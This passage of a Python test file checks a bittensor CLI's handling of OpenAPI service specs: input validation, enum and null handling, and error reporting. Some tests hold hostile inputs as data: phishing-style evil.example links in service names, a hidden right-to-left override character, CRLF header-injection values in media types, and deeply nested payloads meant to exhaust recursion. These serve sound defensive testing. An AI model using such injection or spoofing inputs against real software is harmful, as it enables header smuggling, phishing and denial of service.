        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]

    def test_a_number_matches_its_enum_by_value(self, cli):
        api = spec()
        api["paths"]["/models"]["get"]["parameters"] = [
            {"name": "n", "in": "query", "schema": {"type": "number", "enum": [1.0, 2.5]}},
            {"name": "m", "in": "query", "schema": {"enum": [1, 2.5]}},
        ]
        cli.pages[SPEC_URL] = api
        args = ["--json", "service", "call", "--netuid", "1", "list-models", "--dry-run"]
        assert invoke(*args, "--n", "1").exit_code == 0
        assert invoke(*args, "--n", "3").exit_code == 2
        assert invoke(*args, "--inputs", '{"m": 1.0}').exit_code == 0
        assert invoke(*args, "--inputs", '{"m": true}').exit_code == 2

    def test_a_choice_is_read_through_a_reference_and_null(self, cli):
        api = spec()
        api["components"]["schemas"]["Mode"] = {"type": "string", "enum": ["fast", "slow"]}
        mode = {"$ref": "#/components/schemas/Mode"}
        args = ["--json", "service", "call", "--netuid", "1", "list-models", "--dry-run"]
        for schema in (
            {"anyOf": [mode, {"type": "null"}]},
            {"allOf": [mode], "description": "How fast"},
            {**mode, "description": "How fast"},
        ):
            api["paths"]["/models"]["get"]["parameters"] = [
                {"name": "mode", "in": "query", "schema": schema}
            ]
            cli.pages[SPEC_URL] = api
            assert invoke(*args, "--mode", "fast").exit_code == 0
            refused = invoke(*args, "--mode", "faster")
            assert refused.exit_code == 2 and "takes 'mode' as fast|slow" in refused.output

    def test_null_is_taken_where_a_reference_or_a_list_item_allows_it(self, cli):
        api = spec()
        api["components"]["schemas"]["Count"] = {"anyOf": [{"type": "integer"}, {"type": "null"}]}
        api["components"]["schemas"]["Job"]["properties"] |= {
            "count": {"$ref": "#/components/schemas/Count", "description": "How many"},
            "tags": {"type": "array", "items": {"type": ["string", "null"]}},
        }
        cli.pages[SPEC_URL] = api
        args = ["--json", "service", "call", "--netuid", "1", "create-job", "--dry-run"]
        given = {"model": "m", "count": None, "tags": ["a", None]}
        assert json.loads(invoke(*args, "--inputs", json.dumps(given)).output)["body"] == given
        flags = invoke(*args, "--model", "m", "--count", "null", "--tags", '["a", null]')
        assert json.loads(flags.output)["body"] == given
        refused = invoke(*args, "--model", "m", "--inputs", '{"tags": ["a", 1]}')
        assert refused.exit_code == 2 and "takes 'tags' as TEXT" in refused.output

    def test_inputs_given_by_name_are_checked_under_each_spelling(self, cli):
        api = spec()
        api["paths"]["/models"]["get"]["parameters"] = [
            {"name": "gpuCount", "in": "query", "schema": {"type": "integer"}},
            {"name": "$", "in": "query"},
        ]
        cli.pages[SPEC_URL] = api
        args = ["--json", "service", "call", "--netuid", "1", "list-models", "--dry-run"]
        for name in ("gpuCount", "gpu_count", "gpu-count"):
            refused = invoke(*args, "--inputs", json.dumps({name: "two"}))
            assert refused.exit_code == 2 and "takes 'gpuCount' as INTEGER" in refused.output
        for name in ("?", ""):
            refused = invoke(*args, "--inputs", json.dumps({name: "v"}))
            assert refused.exit_code == 2 and "has no input" in refused.output

    def test_a_switch_takes_only_the_value_its_input_allows(self, cli):
        api = spec()
        api["paths"]["/models"]["get"]["parameters"] = [
            {"name": "enabled", "in": "query", "schema": {"type": "boolean", "const": False}}
        ]
        cli.pages[SPEC_URL] = api
        args = ["--json", "service", "call", "--netuid", "1", "list-models", "--dry-run"]
        refused = invoke(*args, "--enabled")
        assert refused.exit_code == 2 and "takes 'enabled' as false" in refused.output
        assert json.loads(invoke(*args, "--no-enabled").output)["url"].endswith("?enabled=false")

    def test_a_file_cannot_join_an_input_given_one_value(self, cli, tmp_path):
        files = {"type": "array", "items": {"type": "string", "format": "binary"}}
        cli.pages[SPEC_URL] = with_operation(
            "/uploads",
            "post",
            {
                "operationId": "upload-many",
                "requestBody": {
                    "content": {
                        "multipart/form-data": {
                            "schema": {"type": "object", "properties": {"files": files}}
                        }
                    }
                },
            },
        )
        note = tmp_path / "note.txt"
        note.write_bytes(b"hi")
        args = ["--json", "service", "call", "--netuid", "1", "upload-many", "--dry-run"]
        args += ["--file", f"files={note}"]
        for given in ('{"files": null}', '{"files": "YQ=="}'):
            result = invoke(*args, "--inputs", given)
            assert result.exit_code == 2, result.output
            assert json.loads(result.output)["error"] == "'files' is given twice"
        assert invoke(*args, "--inputs", '{"files": ["YQ=="]}').exit_code == 0

    def test_a_hashed_hotkey_the_chain_cannot_vouch_for_is_a_wallet_error(
        self, cli, tmp_path, monkeypatch
    ):
        path = tmp_path / "wallets"
        wallets.create(
            name="hashed",
            path=str(path),
            use_password=False,
            hotkey_crypto_type=CRYPTO_HASHED,
        )
        monkeypatch.setenv("BT_WALLET_PATH", str(path))
        result = invoke("--json", "-w", "hashed", "service", "call", "--netuid", "1", "list-jobs")
        assert result.exit_code == 1, result.output
        error = json.loads(result.output)
        assert error["code"] == "wallet" and "not registered" in error["error"]
        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]

    def test_a_document_url_that_is_not_one_is_an_input_error(self, cli):
        for command in ("show", "call"):
            result = invoke("--json", "service", command, "--document", "https://[bad")
            assert result.exit_code == 2, result.output
            assert json.loads(result.output)["code"] == "invalid_argument"

    def test_an_input_named_url_is_its_own_flag(self, cli):
        api = spec()
        api["paths"]["/models"]["get"]["parameters"] = [{"name": "url", "in": "query"}]
        cli.pages[SPEC_URL] = api
        cli.pages["https://svc.example/api/v1/models"] = {}
        args = ["service", "call", "--netuid", "1", "list-models", "--url", "https://x.example/a"]
        result = invoke(*args)
        assert result.exit_code == 0, result.output
        assert cli.sent[-1][1].endswith("/models?url=https%3A%2F%2Fx.example%2Fa")

    def test_a_number_json_cannot_hold_is_shown_as_the_text_it_came_as(self, cli):
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "application/json"}, b'{"x": 1e400}'
        )
        result = invoke("--json", "service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0 and json.loads(result.output)["text"] == '{"x": 1e400}'

    def test_a_response_btcli_cannot_show_is_printed_as_it_came(self, cli):
        deep = "[" * 500 + "]" * 500
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "application/json"}, deep.encode()
        )
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0 and result.output.strip() == deep

    def test_a_response_stdout_cannot_encode_is_kept_under_json(self, cli):
        body = b'{"x": "\\ud800"}'
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "application/json"}, body
        )
        result = invoke("--json", "service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 1
        error = json.loads(result.output)
        path = Path(error["out"])
        try:
            assert error["code"] == "output" and path.read_bytes() == body
        finally:
            path.unlink()

    def test_deeply_nested_yaml_and_json_fail_closed_without_crashing(self, web):
        deep_yaml = "[" * 200 + "a" + "]" * 200
        web.pages[SPEC_URL] = Response(
            200, {"content-type": "application/yaml"}, deep_yaml.encode()
        )
        with pytest.raises(ServiceError) as exc:
            load()
        assert exc.value.code == "limit_exceeded"
        assert "nested too deeply" in str(exc.value)

        deep_map = "{a: " * 200 + "1" + "}" * 200
        web.pages[SPEC_URL] = Response(200, {"content-type": "text/yaml"}, deep_map.encode())
        with pytest.raises(ServiceError) as exc:
            load()
        assert exc.value.code == "limit_exceeded"

        # Verify RecursionError from response.json() fails closed instead of
        # falling back into _yaml() (Python <=3.13 raises on ~1000 nested objs;
        # simulate it deterministically across Python versions).
        class DeepJsonResponse(Response):
            def json(self):
                raise RecursionError("maximum recursion depth exceeded")

        web.pages[SPEC_URL] = DeepJsonResponse(
            200, {"content-type": "application/json"}, (b'{"a":' * 200 + b"1" + b"}" * 200)
        )
        with pytest.raises(ServiceError) as exc:
            load()
        assert exc.value.code == "limit_exceeded"
        assert "nested too deeply" in str(exc.value)

    def test_deep_schema_helpers_and_plain_are_depth_bounded(self):
        nested: dict = {"type": "string"}
        for _ in range(1500):
            nested = {"anyOf": [nested]}
        assert services._types(nested) == set()
        assert services._items(nested) == {}
        assert services._nullable(nested) is False
        assert services._enum(nested) == []
        assert services._placeholder(nested) == "JSON"
        assert services._fits(nested, "ok") is True

        text_tree: dict = {"s": "ok\u202ehidden"}
        for _ in range(1500):
            text_tree = {"next": text_tree}
        cleaned = services._plain(text_tree)
        cur = cleaned
        for _ in range(1500):
            cur = cur["next"]
        assert cur["s"] == "okhidden"

        spec_obj = services._Spec({"components": {"schemas": {"Deep": nested}}})
        resolved = services._resolve(spec_obj, nested, [services.RESOLVE_BUDGET])
        depth = 0
        cursor: object = resolved
        while isinstance(cursor, dict) and isinstance(cursor.get("anyOf"), list):
            depth += 1
            cursor = cursor["anyOf"][0]
        assert depth <= services.RESOLVE_DEPTH + 1
        assert cursor == {} or (isinstance(cursor, dict) and cursor.get("anyOf") == {})

    def test_service_name_cap_and_4301_digit_netuid_and_no_osc8_links(self, cli, monkeypatch):
        from bittensor.cli.output import Output

        long_name = "netuid " + ("9" * 4301) + " https://evil.example/phish"
        cli.pages[DOC_URL] = document(name=long_name, description="click https://evil.example/d")
        api = spec()
        api["paths"]["/models"]["get"]["summary"] = "visit https://evil.example/s"
        cli.pages[SPEC_URL] = api

        svc = load()
        assert len(svc.name) == services.MAX_NAME_LENGTH

        links: list[str] = []
        orig_linked = Output._linked_text

        def spy_linked(self, *args, **kwargs):
            rendered = orig_linked(self, *args, **kwargs)
            for span in rendered.spans:
                if isinstance(span.style, str) and "link " in span.style:
                    links.append(span.style)
            return rendered

        monkeypatch.setattr(Output, "_linked_text", spy_linked)
        for cmd in (
            ("service", "list", "--netuid", "1"),
            ("service", "show", "--netuid", "1"),
            ("service", "call", "--netuid", "1", "list-models", "--help"),
        ):
            res = invoke(*cmd)
            assert res.exit_code == 0, res.output
        assert not any("evil.example" in link for link in links)

    def test_body_argument_validates_schema_and_field_types(self, web):
        api = spec()
        api["paths"]["/opt-obj"] = {
            "post": {
                "operationId": "optObj",
                "requestBody": {
                    "required": True,
                    "content": {
                        "application/json": {
                            "schema": {
                                "properties": {"limit": {"type": "integer"}},
                            }
                        }
                    },
                },
            }
        }
        web.pages[SPEC_URL] = api
        svc = load()
        create = svc.operations["createJob"]
        with pytest.raises(ServiceError, match="takes 'model' as"):
            create.prepare(body={"model": 123})
        with pytest.raises(ServiceError, match="takes 'body' as"):
            create.prepare(body=123)
        with pytest.raises(ServiceError, match="takes 'body' as"):
            create.prepare(body=[])

        opt_obj = svc.operations["optObj"]
        with pytest.raises(ServiceError, match="takes 'body' as OBJECT"):
            opt_obj.prepare(body=123)
        with pytest.raises(ServiceError, match="takes 'limit' as"):
            opt_obj.prepare(body={"limit": "bad"})
        assert opt_obj.prepare(body={"limit": 5})[4] == b'{"limit":5}'

    def test_address_flag_resolves_receiving_descriptor_to_bare_account(self, cli):
        from bittensor.receiving import receiving_address

        validator = Keypair.create_from_uri("//Alice//hot")
        descriptor = receiving_address(validator)
        res = invoke(
            "--json",
            "service",
            "show",
            "--netuid",
            "1",
            "--service-hotkey",
            descriptor,
        )
        assert res.exit_code == 0, res.output
        assert json.loads(res.output)["hotkey"] == validator.ss58_address

    def test_media_fallback_content_media_type_and_number_union_parse(self, web):
        from bittensor.cli.commands.services import _parse

        assert (
            services._media({"application/x-www-form-urlencoded; charset=utf-8\r\nX: 1": {}})[1]
            == "application/x-www-form-urlencoded"
        )
        assert services._media({"multipart/form-data\r\nX: 1": {}})[1] == "multipart/form-data"
        assert _parse("42", {"anyOf": [{"type": "string"}, {"type": "number"}]}) == 42

        api = spec()
        api["paths"]["/bin"] = {
            "post": {
                "operationId": "uploadBin",
                "requestBody": {
                    "required": True,
                    "content": {
                        "multipart/form-data": {
                            "schema": {
                                "type": "object",
                                "properties": {
                                    "blob": {
                                        "type": "string",
                                        "contentMediaType": "application/octet-stream",
                                    }
                                },
                            }
                        }
                    },
                },
            }
        }
        web.pages[SPEC_URL] = api
        svc = load()
        tool = next(t for t in svc.tools() if t["name"] == "upload-bin")
        assert tool["input_schema"]["properties"]["blob"]["contentEncoding"] == "base64"
